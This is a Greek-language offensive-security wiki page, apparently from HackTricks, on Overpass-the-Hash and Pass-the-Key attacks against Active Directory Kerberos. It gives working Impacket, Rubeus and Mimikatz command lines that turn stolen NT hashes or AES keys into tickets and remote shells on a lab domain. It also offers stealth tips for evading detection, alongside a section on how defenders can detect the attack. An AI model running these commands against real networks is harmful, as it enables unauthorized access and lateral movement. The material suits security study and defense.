# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Πέρα από το Pass the Hash/Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## Overpass the Hash/Pass the Key (PTK)

Η επίθεση **Overpass the Hash/Pass the Key (PTK)** έχει σχεδιαστεί για περιβάλλοντα όπου το παραδοσιακό πρωτόκολλο NTLM είναι περιορισμένο και η πιστοποίηση Kerberos έχει προτεραιότητα. Η επίθεση αξιοποιεί το hash NTLM ή τα κλειδιά AES ενός χρήστη για να ζητήσει δελτία Kerberos, επιτρέποντας μη εξουσιοδοτημένη πρόσβαση σε πόρους του δικτύου.

Για την ακρίβεια:

- Το **Over-Pass-the-Hash** συνήθως σημαίνει τη μετατροπή του **hash NT** σε Kerberos TGT μέσω του κλειδιού Kerberos **RC4-HMAC** .
- Το **Pass-the-Key** είναι η πιο γενική εκδοχή, στην οποία έχετε ήδη ένα κλειδί Kerberos, όπως **AES128/AES256** , και ζητάτε απευθείας ένα TGT με αυτό.

Αυτή η διαφορά έχει σημασία σε ενισχυμένα περιβάλλοντα: αν το **RC4 είναι απενεργοποιημένο** ή δεν θεωρείται πλέον δεδομένο από το KDC, το **hash NT από μόνο του δεν αρκεί** και χρειάζεστε ένα **κλειδί AES** (ή τον κωδικό πρόσβασης σε απλό κείμενο για να το παράγετε).

Για την εκτέλεση αυτής της επίθεσης, το πρώτο βήμα είναι η απόκτηση του hash NTLM ή του κωδικού πρόσβασης του λογαριασμού του στοχευόμενου χρήστη. Αφού εξασφαλίσει αυτές τις πληροφορίες, ο εισβολέας μπορεί να αποκτήσει ένα Ticket Granting Ticket (TGT) για τον λογαριασμό, ώστε να αποκτήσει πρόσβαση σε υπηρεσίες ή μηχανήματα για τα οποία ο χρήστης έχει δικαιώματα.

Η διαδικασία μπορεί να ξεκινήσει με τις ακόλουθες εντολές:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Για περιπτώσεις που απαιτούν AES256, μπορεί να χρησιμοποιηθεί η επιλογή `-aesKey [AES key]`:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

Το `getTGT.py` υποστηρίζει επίσης την απευθείας αίτηση ενός **δελτίου υπηρεσίας μέσω AS-REQ** με `-service <SPN>`, κάτι που μπορεί να είναι χρήσιμο όταν θέλετε δελτίο για συγκεκριμένο SPN χωρίς επιπλέον TGS-REQ:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Επιπλέον, το δελτίο που αποκτήθηκε μπορεί να χρησιμοποιηθεί με διάφορα εργαλεία, όπως τα `smbexec.py` ή `wmiexec.py`, διευρύνοντας το πεδίο της επίθεσης.

Ζητήματα όπως το _PyAsn1Error_ ή το _Το KDC δεν μπορεί να βρει το όνομα_ συνήθως επιλύονται με την ενημέρωση της βιβλιοθήκης Impacket ή με τη χρήση του ονόματος κεντρικού υπολογιστή αντί της διεύθυνσης IP, διασφαλίζοντας τη συμβατότητα με το Kerberos KDC.

Μια εναλλακτική ακολουθία εντολών με το Rubeus.exe δείχνει μια άλλη πτυχή αυτής της τεχνικής:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Αυτή η μέθοδος ακολουθεί την προσέγγιση **Pass the Key** , με έμφαση στην ιδιοποίηση και την άμεση χρήση του δελτίου για σκοπούς πιστοποίησης. Στην πράξη:

- Το `Rubeus asktgt` στέλνει το ίδιο το **ακατέργαστο Kerberos AS-REQ/AS-REP** και **δεν** χρειάζεται δικαιώματα διαχειριστή, εκτός αν θέλετε να στοχεύσετε άλλη περίοδο σύνδεσης με το `/luid` ή να δημιουργήσετε ξεχωριστή με το `/createnetonly`.<sup>[[2]](#references)</sup>
- Το `mimikatz sekurlsa::pth` εισάγει τροποποιημένα διαπιστευτήρια σε μια περίοδο σύνδεσης και, επομένως, **αλληλεπιδρά με το LSASS**, κάτι που συνήθως απαιτεί τοπικά δικαιώματα διαχειριστή ή `SYSTEM` και είναι πιο εύκολα ανιχνεύσιμο από τα συστήματα EDR.

Παραδείγματα με το Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Για συμμόρφωση με τις απαιτήσεις επιχειρησιακής ασφάλειας και χρήση AES256, μπορεί να εκτελεστεί η ακόλουθη εντολή:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

Η επιλογή `/opsec` είναι σχετική, επειδή η κίνηση που δημιουργεί το Rubeus διαφέρει ελαφρώς από την εγγενή κίνηση Kerberos των Windows. Σημειώστε επίσης ότι η επιλογή `/opsec` προορίζεται για κίνηση **AES256**· η χρήση της με RC4 συνήθως απαιτεί την επιλογή `/force`, γεγονός που αναιρεί σε μεγάλο βαθμό τον σκοπό της, καθώς το **RC4 σε σύγχρονους τομείς αποτελεί από μόνο του ισχυρή ένδειξη**.

## <span class="translation-source-anchor" id="detection-notes"></span>Σημειώσεις ανίχνευσης

Κάθε αίτηση TGT δημιουργεί το **συμβάν `4768`** στον DC. Στις τρέχουσες εκδόσεις των Windows, αυτό το συμβάν περιλαμβάνει περισσότερα χρήσιμα πεδία απ’ όσα αναφέρουν παλαιότερα κείμενα:

- Το `TicketEncryptionType` δείχνει τον τύπο κρυπτογράφησης που χρησιμοποιήθηκε για το TGT που εκδόθηκε. Οι τυπικές τιμές είναι `0x17` για **RC4-HMAC**, `0x11` για **AES128** και `0x12` για **AES256**.<sup>[[3]](#references)</sup>
- Τα ενημερωμένα συμβάντα αποκαλύπτουν επίσης τα `SessionKeyEncryptionType`, `PreAuthEncryptionType` και τους τύπους κρυπτογράφησης που διαφημίζει ο πελάτης, διευκολύνοντας τη διάκριση της **πραγματικής εξάρτησης από το RC4** από τα παραπλανητικά παλαιού τύπου προεπιλεγμένα δεδομένα.
- Η εμφάνιση της τιμής `0x17` σε ένα σύγχρονο περιβάλλον αποτελεί ένδειξη ότι ο λογαριασμός, ο κεντρικός υπολογιστής ή η εφεδρική διαδρομή του KDC εξακολουθεί να επιτρέπει το RC4 και, επομένως, διευκολύνει περισσότερο το Over-Pass-the-Hash που βασίζεται σε NT hash.

Η Microsoft μειώνει σταδιακά τη χρήση του RC4 ως προεπιλογής από τις ενημερώσεις ενίσχυσης της ασφάλειας του Kerberos του Νοεμβρίου 2022 και οι τρέχουσες δημοσιευμένες οδηγίες είναι να **καταργηθεί το RC4 ως προεπιλεγμένος τύπος κρυπτογράφησης για τους ελεγκτές τομέα AD έως το τέλος του δεύτερου τριμήνου του 2026**. Από επιθετική σκοπιά, αυτό σημαίνει ότι το **Pass-the-Key με AES** αποτελεί ολοένα και πιο αξιόπιστη μέθοδο, ενώ το κλασικό **OpTH μόνο με NT hash** θα αποτυγχάνει όλο και συχνότερα σε περιβάλλοντα με ενισχυμένη ασφάλεια.<sup>[[3]](#references)</sup>

Για περισσότερες λεπτομέρειες σχετικά με τους τύπους κρυπτογράφησης του Kerberos και τη σχετική συμπεριφορά έκδοσης εισιτηρίων, δείτε:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Πιο διακριτική εκδοχή

> [!WARNING]
> Κάθε περίοδος σύνδεσης μπορεί να έχει μόνο ένα ενεργό TGT κάθε φορά, γι’ αυτό προσέξτε.

1. Δημιουργήστε μια νέα περίοδο σύνδεσης με την εντολή **`make_token`** από το Cobalt Strike.
2. Στη συνέχεια, χρησιμοποιήστε το Rubeus για να δημιουργήσετε ένα TGT για τη νέα περίοδο σύνδεσης χωρίς να επηρεάσετε την υπάρχουσα.

Μπορείτε να πετύχετε παρόμοια απομόνωση απευθείας από το Rubeus, χρησιμοποιώντας μια αναλώσιμη περίοδο σύνδεσης **τύπου σύνδεσης 9** :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Έτσι αποφεύγετε την αντικατάσταση του TGT της τρέχουσας περιόδου σύνδεσης και συνήθως είναι ασφαλέστερο από την εισαγωγή του εισιτηρίου στην υπάρχουσα περίοδο σύνδεσής σας.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Tarlogic - Kerberos (II): Πώς να επιτεθείτε στο Kerberos;](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (αποθετήριο GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Εντοπισμός και αποκατάσταση της χρήσης RC4 στο Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

